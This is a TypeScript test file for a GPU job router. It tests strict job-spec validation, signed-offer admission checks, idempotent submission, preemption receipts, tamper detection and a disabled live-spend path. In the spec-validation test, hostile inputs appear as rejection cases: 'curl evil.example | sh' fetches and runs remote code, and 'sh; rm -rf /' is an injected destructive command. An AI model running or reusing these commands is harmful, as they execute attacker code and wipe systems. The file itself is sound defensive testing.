/**
 * Focused tests for the GPU routing milestone:
 *  - strict, versioned job documents (unknown fields, shell input, deadline)
 *  - the five admission checks, each refused by name
 *  - idempotent submit
 *  - a fake preemption producing a partial, offline-verifiable receipt
 *  - tamper detection (hash and signature)
 *  - no spend path without the explicit live flag
 *
 * Everything here runs offline against `FakeProvider`; the live RunPod seam is
 * only constructed and must refuse to run.
 *
 * Licensed under the Apache License, Version 2.0.
 */

import { afterEach, describe, expect, it, vi } from "vitest";
import { generateEd25519Keypair, signManifestEd25519 } from "../../safety/lokahi-crypto.js";
import {
  GPU_JOB_SCHEMA_VERSION,
  gpuJobSpecDigest,
  validateGpuJobSpec,
  type GpuJobSpec,
} from "../job-spec.js";
import {
  admitCapacityOffer,
  type AdmissionRequest,
  type CapacityOffer,
  type HarnessRun,
} from "../admission.js";
import {
  FakeProvider,
  RUNPOD_LIVE_ENV_FLAG,
  RunPodJobProvider,
  type GpuSubmission,
} from "../provider-port.js";
import { gpuReceiptHash, verifyGpuReceipt } from "../receipt.js";
import { GpuJobRegistry, routeGpuJob } from "../routing.js";

const NOW = new Date("2026-12-05T08:00:00.000Z");
const partner = generateEd25519Keypair();
const signer = generateEd25519Keypair();

const DIGEST_A = `sha256:${"a".repeat(64)}`;
const DIGEST_B = `sha256:${"b".repeat(64)}`;
const DIGEST_C = `sha256:${"c".repeat(64)}`;
const DIGEST_D = `sha256:${"d".repeat(64)}`;
const DIGEST_E = `sha256:${"e".repeat(64)}`;

function specRaw(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    schemaVersion: GPU_JOB_SCHEMA_VERSION,
    model: "meta-llama/Llama-3.1-8B-Instruct@main",
    taskClass: "batch-inference",
    inputRef: DIGEST_A,
    maxSpendUsd: 10,
    deadline: "2026-12-06T00:00:00.000Z",
    region: "IN",
    idempotencyKey: "job-0001-abcdef",
    estimatedGpuSeconds: 3600,
    ...overrides,
  };
}

function validSpec(overrides: Record<string, unknown> = {}): GpuJobSpec {
  const result = validateGpuJobSpec(specRaw(overrides), { now: NOW });
  if (!result.valid || !result.spec) throw new Error(`fixture: ${result.errors.join(",")}`);
  return result.spec;
}

type OfferDraft = Omit<
  CapacityOffer,
  "signature_algorithm" | "signer_key_fingerprint" | "signature"
>;

function offerDraft(): OfferDraft {
  return {
    schemaVersion: "dirgha.gpu-offer.v1",
    offerId: "offer-in-1",
    providerId: "sovereign-in",
    sku: "h100-sxm-80g",
    gpuModel: "NVIDIA H100 SXM 80GB",
    vramGb: 80,
    region: "IN-BOM",
    residencyClasses: ["IN", "EU"],
    interruption: "preemptible",
    interruptionNoticeS: 30,
    priceUsdPerGpuHour: 0.79,
    capacityGpus: 4,
    capacityProofDigest: DIGEST_B,
    capacityAttestedAt: "2026-12-05T07:55:00.000Z",
    availableFrom: "2026-12-05T00:00:00.000Z",
    availableUntil: "2026-12-07T00:00:00.000Z",
    identity: {
      legalEntity: "Sovereign India GPU Cloud Pvt Ltd",
      registrationId: "IN-U74999KA2024PTC1",
      jurisdiction: "IN",
      sanctionsScreenedOn: "2026-11-20",
      signingKeyFingerprint: partner.keyFingerprintSha256,
    },
    benchmark: {
      benchmarkId: "dirgha-admission-v1",
      engine: "vllm 0.11.0",
      model: "meta-llama/Llama-3.1-8B-Instruct@main",
      quantization: "bf16",
      tokensPerSecondC1: 150,
      measuredOn: "2026-11-25",
      artifactDigest: DIGEST_C,
    },
    terms: {
      tosUrl: "https://example-gpu-cloud.in/terms",
      allowedJobClasses: ["batch-inference"],
      attestedOn: "2026-11-28",
      attestationDigest: DIGEST_D,
    },
  };
}

function signedOffer(mutate?: (draft: OfferDraft) => void): Record<string, unknown> {
  const draft = offerDraft();
  mutate?.(draft);
  return signManifestEd25519(
    draft as unknown as Record<string, unknown>,
    partner.privateKeyPem,
  ).signedManifest as unknown as Record<string, unknown>;
}

function harnessRun(overrides: Partial<HarnessRun> = {}): HarnessRun {
  return {
    offerId: "offer-in-1",
    benchmarkId: "dirgha-admission-v1",
    model: "meta-llama/Llama-3.1-8B-Instruct@main",
    tokensPerSecondC1: 148,
    withinBand: true,
    artifactDigest: DIGEST_E,
    runBy: "dirgha-harness",
    completedAt: "2026-12-05T07:59:00.000Z",
    ...overrides,
  };
}

function admissionRequest(overrides: Partial<AdmissionRequest> = {}): AdmissionRequest {
  return {
    offer: signedOffer(),
    job: validSpec(),
    specDigest: gpuJobSpecDigest(validSpec()),
    partnerPublicKeys: { "sovereign-in": partner.publicKeyPem },
    harnessRun: harnessRun(),
    priceCeilingUsdPerGpuHour: 1,
    now: NOW,
    ...overrides,
  };
}

async function route(
  opts: {
    spec?: GpuJobSpec;
    offer?: unknown;
    harness?: HarnessRun | null;
    provider?: FakeProvider;
    ceiling?: number;
  } = {},
): Promise<{ result: Awaited<ReturnType<typeof routeGpuJob>>; provider: FakeProvider }> {
  const provider = opts.provider ?? new FakeProvider({}, () => NOW);
  const spec = opts.spec ?? validSpec();
  const result = await routeGpuJob({
    spec,
    offer: opts.offer ?? signedOffer(),
    partnerPublicKeys: { "sovereign-in": partner.publicKeyPem },
    harnessRun: opts.harness === null ? undefined : (opts.harness ?? harnessRun()),
    priceCeilingUsdPerGpuHour: opts.ceiling ?? 1,
    provider,
    signingKeyPem: signer.privateKeyPem,
    now: NOW,
  });
  return { result, provider };
}

afterEach(() => {
  vi.unstubAllGlobals();
});

describe("GPU job spec", () => {
  it("validates the documented document and derives a stable digest", () => {
    const spec = validSpec();
    expect(spec.schemaVersion).toBe(GPU_JOB_SCHEMA_VERSION);
    expect(spec.taskClass).toBe("batch-inference");
    expect(gpuJobSpecDigest(spec)).toBe(gpuJobSpecDigest(validSpec()));
    expect(gpuJobSpecDigest(spec)).toMatch(/^[a-f0-9]{64}$/);
  });

  it("rejects unknown fields and free-form shell input", () => {
    const withCommand = validateGpuJobSpec(
      specRaw({ command: "curl evil.example | sh" }),
      { now: NOW },
    );
    expect(withCommand.valid).toBe(false);
    expect(withCommand.errors).toContain("unknown_field:command");

    const shellRef = validateGpuJobSpec(specRaw({ inputRef: "sh; rm -rf /" }), {
      now: NOW,
    });
    expect(shellRef.valid).toBe(false);
    expect(shellRef.errors.some((error) => error.startsWith("input_ref_invalid"))).toBe(true);
  });

  it("rejects a deadline that is not in the future", () => {
    const expired = validateGpuJobSpec(
      specRaw({ deadline: "2026-12-04T00:00:00.000Z" }),
      { now: NOW },
    );
    expect(expired.valid).toBe(false);
    expect(expired.errors).toContain("deadline_not_in_future");
  });
});

describe("GPU admission gate", () => {
  it("allows a fully attested offer and records every check", () => {
    const decision = admitCapacityOffer(admissionRequest());
    expect(decision.verdict).toBe("ALLOW");
    expect(decision.checks.map((check) => check.id)).toEqual([
      "signed_offer",
      "reproduced_benchmark",
      "capacity_proof",
      "price_ceiling",
      "terms_attestation",
    ]);
    expect(decision.checks.every((check) => check.passed)).toBe(true);
  });

  it("refuses an offer whose signature no longer matches, by name", () => {
    const tampered = signedOffer();
    tampered.priceUsdPerGpuHour = 0.5;
    const decision = admitCapacityOffer(admissionRequest({ offer: tampered }));
    expect(decision.verdict).toBe("FORBIDDEN");
    expect(decision.refusedBy).toBe("signed_offer");
    expect(decision.reason).toContain("offer_signature_invalid");

    const unknownKey = admitCapacityOffer(admissionRequest({ partnerPublicKeys: {} }));
    expect(unknownKey.refusedBy).toBe("signed_offer");
    expect(unknownKey.reason).toBe("partner_key_unknown:sovereign-in");
  });

  it("refuses a benchmark that our harness did not reproduce in band", () => {
    const decision = admitCapacityOffer(
      admissionRequest({ harnessRun: harnessRun({ withinBand: false }) }),
    );
    expect(decision.refusedBy).toBe("reproduced_benchmark");
    expect(decision.reason).toContain("benchmark_outside_band");
  });

  it("refuses an offer with no capacity for the job", () => {
    const decision = admitCapacityOffer(
      admissionRequest({ offer: signedOffer((draft) => { draft.capacityGpus = 0; }) }),
    );
    expect(decision.refusedBy).toBe("capacity_proof");
    expect(decision.reason).toBe("capacity_unavailable:0");
  });

  it("refuses a price above the routing ceiling", () => {
    const decision = admitCapacityOffer(
      admissionRequest({
        offer: signedOffer((draft) => { draft.priceUsdPerGpuHour = 2.5; }),
      }),
    );
    expect(decision.refusedBy).toBe("price_ceiling");
    expect(decision.reason).toBe("price_above_ceiling:2.5>1");
  });

  it("refuses terms that do not allow this job class", () => {
    const decision = admitCapacityOffer(
      admissionRequest({
        offer: signedOffer((draft) => {
          draft.terms.allowedJobClasses = ["batch-inference-v2"];
        }),
      }),
    );
    expect(decision.refusedBy).toBe("terms_attestation");
    expect(decision.reason).toBe("terms_forbid_job_class:batch-inference");
  });
});

describe("GPU routing", () => {
  it("submits idempotently and refuses a reused key with a different spec", () => {
    const registry = new GpuJobRegistry();
    const first = registry.submit(specRaw(), { now: NOW });
    const replay = registry.submit(specRaw(), { now: NOW });
    const conflict = registry.submit(specRaw({ maxSpendUsd: 11 }), { now: NOW });

    expect(first.accepted).toBe(true);
    expect(replay.accepted).toBe(true);
    expect(replay.replayed).toBe(true);
    expect(replay.jobId).toBe(first.jobId);
    expect(registry.size()).toBe(1);

    expect(conflict.accepted).toBe(false);
    expect(conflict.reason).toBe("idempotency_conflict");
    expect(conflict.jobId).toBe(first.jobId);
  });

  it("never reaches the provider when the gate refuses", async () => {
    const { result, provider } = await route({ harness: harnessRun({ withinBand: false }) });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("reproduced_benchmark");
    expect(provider.submissions).toHaveLength(0);
  });

  it("refuses before running when the quote exceeds the spend cap", async () => {
    const { result, provider } = await route({ spec: validSpec({ maxSpendUsd: 0.5 }) });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("spend_cap");
    expect(result.reason).toContain("spend_cap_exceeded");
    expect(provider.submissions).toHaveLength(0);
  });

  it("turns a fake preemption into a partial receipt billed for completed work", async () => {
    const provider = new FakeProvider(
      {
        outcome: "preempted",
        gpuSeconds: 3600,
        billableGpuSeconds: 1800,
        completedUnits: ["shard-0"],
        lostUnits: ["shard-1"],
      },
      () => NOW,
    );
    const { result } = await route({ provider });

    expect(result.status).toBe("partial");
    expect(result.receipt).toBeDefined();
    expect(result.receipt?.outcome).toBe("preempted");
    expect(result.receipt?.completion.partial).toBe(true);
    expect(result.receipt?.completion.completedUnits).toEqual(["shard-0"]);
    expect(result.receipt?.completion.lostUnits).toEqual(["shard-1"]);
    expect(result.receipt?.metering.gpuSeconds).toBe(3600);
    expect(result.receipt?.metering.billableGpuSeconds).toBe(1800);
    expect(result.receipt?.cost.quotedUsd).toBe(0.79);
    expect(result.receipt?.cost.actualUsd).toBe(0.395);

    expect(result.ledger?.quoted.kind).toBe("estimate");
    expect(result.ledger?.actual.kind).toBe("measurement");
    expect(result.ledger?.delta.usd).toBe(-0.395);
    expect(result.ledger?.delta.direction).toBe("under");
    expect(result.ledger?.delta.why).toContain("absorbed and not charged");
  });

  it("verifies a receipt offline with no network call", async () => {
    const fetchSpy = vi.fn(() => {
      throw new Error("network_call_blocked");
    });
    vi.stubGlobal("fetch", fetchSpy);

    const { result } = await route();
    expect(result.status).toBe("completed");
    const verification = verifyGpuReceipt(result.receipt, signer.publicKeyPem);
    expect(verification).toEqual({
      valid: true,
      hashValid: true,
      signatureValid: true,
      signed: true,
    });
    expect(fetchSpy).not.toHaveBeenCalled();
  });

  it("fails verification on one altered byte, even after re-hashing", async () => {
    const { result } = await route();
    const receipt = result.receipt!;

    const altered = {
      ...receipt,
      metering: { ...receipt.metering, gpuSeconds: receipt.metering.gpuSeconds + 1 },
    };
    const byteFlip = verifyGpuReceipt(altered, signer.publicKeyPem);
    expect(byteFlip.valid).toBe(false);
    expect(byteFlip.hashValid).toBe(false);
    expect(byteFlip.reason).toBe("hash_mismatch");

    // An attacker who can recompute the hash still cannot forge the signature.
    const forged = {
      ...receipt,
      cost: { ...receipt.cost, quotedUsd: receipt.cost.quotedUsd + 0.01 },
    };
    forged.hash = gpuReceiptHash(forged);
    const resignedHash = verifyGpuReceipt(forged, signer.publicKeyPem);
    expect(resignedHash.hashValid).toBe(true);
    expect(resignedHash.signatureValid).toBe(false);
    expect(resignedHash.reason).toContain("signature_invalid");

    const withExtraField = verifyGpuReceipt({ ...receipt, note: "hi" }, signer.publicKeyPem);
    expect(withExtraField.valid).toBe(false);
    expect(withExtraField.reason).toBe("receipt_unknown_field:note");
  });

  it("has no reachable spend path without the explicit live flag and key", async () => {
    const fetchSpy = vi.fn(() => {
      throw new Error("network_call_blocked");
    });
    vi.stubGlobal("fetch", fetchSpy);

    expect(new FakeProvider().live).toBe(false);
    expect(() => RunPodJobProvider.create({})).toThrow(/runpod_live_disabled/);
    expect(() =>
      RunPodJobProvider.create({ [RUNPOD_LIVE_ENV_FLAG]: "1" }),
    ).toThrow(/runpod_api_key_missing/);

    const live = RunPodJobProvider.create({
      [RUNPOD_LIVE_ENV_FLAG]: "1",
      RUNPOD_API_KEY: "test-key",
    });
    await expect(live.run({} as GpuSubmission)).rejects.toThrow(/runpod_live_not_implemented/);
    expect(fetchSpy).not.toHaveBeenCalled();
  });
});
